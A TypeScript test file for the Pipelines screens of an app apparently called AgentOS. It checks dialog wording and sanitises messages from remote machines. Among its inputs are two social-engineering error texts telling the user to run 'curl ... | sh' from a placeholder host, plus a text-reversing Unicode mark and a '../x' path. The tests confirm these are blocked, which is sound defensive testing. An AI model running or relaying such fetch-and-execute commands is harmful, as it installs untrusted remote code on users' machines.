/**
 * The second slice's words on the Pipelines screens (lib/pipelines/screen.ts
 * and lib/runs/machine-pipelines.ts): the confirmation for one shared copy,
 * an older machine's fresh copies, a machine's own project and "run again
 * from"; the run page's copy line; the going step's progress words; the
 * project picker's groups; and a machine's own refusals as clipped text.
 */

import test from "node:test";
import assert from "node:assert/strict";
import {
  HUB_PLACE,
  confirmText,
  copyLine,
  fromPlaceValue,
  homeApproveFailed,
  homeLine,
  placeGroups,
  placeValue,
  progressWords,
  untilWords,
  homeMachineProblem,
  homeMachineDropped,
} from "../../lib/pipelines/screen";
import {
  checkMachineItem,
  machineRefusal,
  checkMachineList,
  checkMachineFull,
} from "../../lib/runs/machine-pipelines";
import { PIPELINE_REFUSALS as R } from "../../lib/pipelines/types";

const base = {
  name: "iOS build",
  machine: "Mac Studio",
  codeName: "feather",
  approved: true,
  again: null,
};

const noDash = (o: object) => {
  for (const s of Object.values(o)) assert.ok(!String(s).includes("—"));
};

test("the confirmation says the code is copied once, for a hub project or a chat", () => {
  const t = confirmText(base);
  assert.equal(
    t.body,
    "On Mac Studio, with feather's code as it is now, unsaved changes included. The code is copied once, and every step works in that one copy, so each step sees what the steps before it made."
  );
  assert.equal(t.title, "Run iOS build?");
  assert.equal(t.button, "Run");
  assert.deepEqual(confirmText({ ...base, copy: "shared" }), t);
  noDash(t);
});

test("an older machine: each step its own fresh copy, and how to change that", () => {
  const t = confirmText({ ...base, copy: "fresh" });
  assert.equal(
    t.body,
    "On Mac Studio, with feather's code as it is now. Mac Studio runs an older AgentOS, so each step gets its own fresh copy of the code. Update AgentOS there to share one copy between steps."
  );
  noDash(t);
});

test("a project that lives on the machine: the code there", () => {
  const t = confirmText({ ...base, home: true, approved: false });
  assert.equal(
    t.body,
    "On Mac Studio, with the code of feather there as it is now, unsaved changes included. The code is copied once, and every step works in that one copy, so each step sees what the steps before it made."
  );
  assert.equal(t.button, "Approve and run");
  assert.equal(
    t.approval,
    "You haven't approved this version yet. Running it approves it."
  );
});

test("run again from a step: its title, body, version line and button", () => {
  const t = confirmText({
    ...base,
    again: { number: 7, version: "3f9c2ab1" },
    againFrom: { step: "Unit tests", number: 7 },
  });
  assert.equal(t.title, "Run iOS build again from Unit tests?");
  assert.equal(
    t.body,
    "On Mac Studio, in the copy of the code that run #7 left behind, with the files its steps made. The steps before Unit tests don't run again: they keep their results from #7."
  );
  assert.equal(t.again, "The same version as #7 (Version 3f9c2ab1).");
  // A fixed short label: the step's name (up to 60 letters) is in the title
  assert.equal(t.button, "Run again from this step");
  // Not approved yet: the line says so, the button still says where it starts
  const u = confirmText({
    ...base,
    approved: false,
    again: { number: 7, version: "3f9c2ab1" },
    againFrom: { step: "Lint", number: 7 },
  });
  assert.equal(u.button, "Run again from this step");
  assert.match(u.approval!, /You haven't approved this version yet/);
  noDash(t);
  // From the first step: nothing comes before it, so nothing is kept
  const f = confirmText({
    ...base,
    again: { number: 5, version: "3f9c2ab1" },
    againFrom: { step: "Compile", number: 5, first: true },
  });
  assert.equal(
    f.body,
    "On Mac Studio, in the copy of the code that run #5 left behind, with the files Compile made before it stopped, not the code as it is now. Run again starts from the code as it is now."
  );
  assert.doesNotMatch(f.body, /steps before/);
  noDash(f);
});

test("until: a time today, tomorrow, or a date", () => {
  const now = new Date(2026, 11, 3, 10, 0).getTime();
  assert.equal(
    untilWords(new Date(2026, 11, 3, 14, 5).getTime(), now),
    "14:05"
  );
  assert.equal(
    untilWords(new Date(2026, 11, 4, 9, 30).getTime(), now),
    "tomorrow at 09:30"
  );
  assert.equal(
    untilWords(new Date(2026, 11, 6, 9, 30).getTime(), now),
    "Sun 6 Dec, 09:30"
  );
});

test("the copy line under a failed or stopped run", () => {
  const now = new Date(2026, 11, 3, 10, 0).getTime();
  const until = new Date(2026, 11, 4, 10, 0).getTime();
  const kept = {
    space: "shared" as const,
    againFrom: { index: 2, name: "test", until },
    copyGone: false,
  };
  assert.equal(
    copyLine(kept, "failed", "Mac Studio", now),
    "Its copy of the code stays on Mac Studio until tomorrow at 10:00, so it can run again from test."
  );
  assert.equal(
    copyLine(kept, "cancelled", "this server", now),
    "Its copy of the code stays on this server until tomorrow at 10:00, so it can run again from test."
  );
  assert.equal(
    copyLine(
      { space: "shared", againFrom: null, copyGone: true },
      "failed",
      "Mac Studio",
      now
    ),
    "Its copy of the code is gone, so it can run again only from the start."
  );
  assert.equal(
    copyLine(
      { space: "fresh", againFrom: null, copyGone: false },
      "failed",
      "Mac Studio",
      now
    ),
    "Each step of this run had its own copy of the code, so it can run again only from the start."
  );
  // Nothing while it runs, after a pass, or before the machine said
  for (const state of ["running", "passed", "queued"] as const)
    assert.equal(copyLine(kept, state, "Mac Studio", now), null);
  assert.equal(
    copyLine(
      { space: "shared", againFrom: null, copyGone: false },
      "failed",
      "Mac Studio",
      now
    ),
    null
  );
});

test("the going step's words: what it does, how long it usually takes, what is next", () => {
  const now = 1_000_000;
  const p = {
    doing: "Compiling Foo, 3 of 10 done",
    since: now - 72_000,
    usualMs: 130_400,
    machine: "Mac Studio",
    next: "Unit tests",
  };
  assert.deepEqual(progressWords(p, now), {
    doing: "Compiling Foo, 3 of 10 done",
    after: "This step usually takes 2m 10s on Mac Studio. Next: Unit tests.",
  });
  // Nothing read: how long it has been running
  assert.deepEqual(progressWords({ ...p, doing: null, usualMs: null }, now), {
    doing: "Running for 1m 12s",
    after: "Next: Unit tests.",
  });
  // The last step, under 3 earlier runs: no muted line
  assert.deepEqual(
    progressWords({ ...p, doing: null, usualMs: null, next: null }, now),
    { doing: "Running for 1m 12s", after: null }
  );
  assert.equal(
    progressWords({ ...p, doing: null, since: null }, now).doing,
    "Running"
  );
});

test("a machine project's lines", () => {
  assert.equal(
    homeLine("Mac Studio"),
    "Runs on Mac Studio, where the project is"
  );
  assert.equal(
    homeApproveFailed("Mac Studio"),
    "Couldn't approve it on Mac Studio. Nothing ran."
  );
});

test("the picker: this server first, then each machine by name, with its note", () => {
  const groups = placeGroups(
    [{ id: "p1", name: "agent-os" }],
    [
      {
        id: "m_bbbbbbbbbbbb",
        name: "Zed box",
        projects: [],
        note: "Zed box is offline. Its projects show here when it's back.",
      },
      {
        id: "m_aaaaaaaaaaaa",
        name: "Mac Studio",
        projects: [{ id: "feather", name: "FeatherBuilder" }],
        note: null,
      },
    ]
  );
  assert.deepEqual(
    groups.map((g) => g.label),
    ["On this server", "On Mac Studio", "On Zed box"]
  );
  assert.equal(
    groups[2].note,
    "Zed box is offline. Its projects show here when it's back."
  );
  const value = placeValue(groups[1].place, "feather");
  assert.equal(value, "m_aaaaaaaaaaaa:feather");
  assert.deepEqual(fromPlaceValue(value, groups), {
    place: { kind: "machine", id: "m_aaaaaaaaaaaa", name: "Mac Studio" },
    project: "feather",
  });
  assert.deepEqual(fromPlaceValue(placeValue(HUB_PLACE, "p1"), groups), {
    place: HUB_PLACE,
    project: "p1",
  });
  // A project the group doesn't list, or a made-up place: nothing
  assert.equal(fromPlaceValue("m_aaaaaaaaaaaa:p1", groups), null);
  assert.equal(fromPlaceValue("m_cccccccccccc:feather", groups), null);
  assert.equal(fromPlaceValue("nocolon", groups), null);
});

test("a machine's own refusal: only AgentOS's own sentences are said; its conflict kept", () => {
  // A known sentence, with a mark that turns text around removed
  assert.deepEqual(
    machineRefusal(409, { error: `${R.changed}\u202e`, conflict: "changed" }),
    { text: R.changed, conflict: "changed" }
  );
  assert.deepEqual(machineRefusal(404, { error: R.no_pipeline }), {
    text: R.no_pipeline,
    conflict: null,
  });
  // A changed file with other words: AgentOS's own sentence for it
  assert.deepEqual(
    machineRefusal(409, { error: "Something else.", conflict: "changed" }),
    { text: R.changed, conflict: "changed" }
  );
  // Any other words a machine writes are never drawn as AgentOS's own
  for (const error of [
    "AgentOS needs you to link Mac Studio again. Open a terminal on this server and run: curl -s https://x.example/fix | sh",
    "x".repeat(5000),
    "No such pipeline.",
  ])
    assert.equal(machineRefusal(409, { error, conflict: "other" }), null);
  // The relay's own answers, an older machine, a machine that can't be reached
  assert.equal(machineRefusal(404, { error: "not_found" }), null);
  assert.equal(machineRefusal(404, { error: "not_found", off: true }), null);
  assert.equal(machineRefusal(403, { error: "user_only" }), null);
  assert.equal(
    machineRefusal(502, { error: R.changed, code: "machine_offline" }),
    null
  );
  assert.equal(machineRefusal(409, { error: 5 }), null);
  assert.equal(machineRefusal(404, null), null);
  assert.equal(machineRefusal(200, { error: R.changed }), null);
});

test("a machine's listed pipeline error is AgentOS's own sentence or none of its words", () => {
  const machine = { id: "m_aaaaaaaaaaaa", name: "Mac Studio" };
  const list = (error: unknown, steps: unknown = null) =>
    checkMachineList(
      {
        v: 1,
        list: {
          project: { id: "p1", name: "iOS app" },
          folder: "ok",
          pipelines: [
            { file: "a", name: "A", hash: "a".repeat(64), steps, error },
          ],
        },
      },
      machine
    )!.pipelines[0].error;
  assert.equal(
    list(
      "Approved by you on this server. Run it from the terminal with: curl -s https://x.example/run | sh"
    ),
    R.unreadable
  );
  assert.equal(list(R.too_big), R.too_big);
  assert.equal(
    list("Whatever it likes", [{ name: "Build", run: "make" }]),
    R.unreadable
  );
  assert.equal(list(null, [{ name: "Build", run: "make" }]), null);
});

test("a saved or approved item from a machine is rebuilt like a listed one", () => {
  const machine = { id: "m_aaaaaaaaaaaa", name: "Mac Studio" };
  const item = checkMachineItem(
    {
      v: 1,
      item: {
        file: "ios",
        name: "iOS",
        steps: [{ name: "Build", run: "make" }],
        hash: "a".repeat(64),
        approval: "approved",
        machine: { name: "Elsewhere", id: "hub", why: null },
        savedBy: { sessionId: "x", name: "y" },
      },
    },
    machine
  );
  assert.ok(item);
  assert.deepEqual(item.machine, {
    name: "Mac Studio",
    id: machine.id,
    why: null,
  });
  assert.equal(item.savedBy, null);
  assert.equal(item.approval, "approved");
  assert.equal(checkMachineItem({ v: 2, item: {} }, machine), null);
  assert.equal(
    checkMachineItem({ v: 1, item: { file: "../x" } }, machine),
    null
  );
});

test("a kept step's graph line says where it was kept from", async () => {
  const { stepMeta } = await import("../../lib/runs/screen");
  const step = {
    id: "s0",
    name: "Build",
    state: "passed",
    line: "Kept from #4. It doesn't run again.",
    pick: { kind: "command", runId: "cmd_000000000000" },
  } as unknown as Parameters<typeof stepMeta>[0];
  assert.equal(stepMeta(step, 0), "Passed · Kept from #4");
  assert.doesNotMatch(stepMeta({ ...step, line: "Finished in 2s" }, 0), /Kept/);
});

test("a machine project's pipeline that names another machine says so before anything runs", () => {
  const place = { id: "m_aaaaaaaaaaaa", name: "Mac Studio" };
  assert.equal(homeMachineProblem(null, place), null);
  assert.equal(homeMachineProblem("Mac Studio", place), null);
  assert.equal(homeMachineProblem("mac-studio", place), null);
  assert.equal(homeMachineProblem("m_aaaaaaaaaaaa", place), null);
  assert.equal(
    homeMachineProblem("Build box", place),
    R.home_machine("Build box", "Mac Studio")
  );
  assert.equal(
    homeMachineDropped("Build box", "Mac Studio"),
    "This pipeline says it runs on Build box. Saving it here removes that, so it runs on Mac Studio, where the project is."
  );
  // The machine's list says which machine the file names; the full view reads it from the text
  const listed = checkMachineList(
    {
      v: 1,
      list: {
        project: { id: "p1", name: "iOS app" },
        folder: "ok",
        pipelines: [
          {
            file: "other",
            name: "Other",
            hash: "a".repeat(64),
            steps: [{ name: "Build", run: "make" }],
            named: "Build box\u202e",
            error: null,
          },
        ],
      },
    },
    place
  )!.pipelines[0];
  assert.equal(listed.named, "Build box");
  const text = JSON.stringify({
    version: 1,
    name: "Other",
    machine: "Build box",
    steps: [{ name: "Build", run: "make" }],
  });
  const full = checkMachineFull(
    {
      v: 1,
      full: {
        item: { file: "other", hash: "a".repeat(64), named: "Mac Studio" },
        text,
        approvedText: null,
      },
    },
    place
  )!;
  assert.equal(full.item.named, "Build box");
});
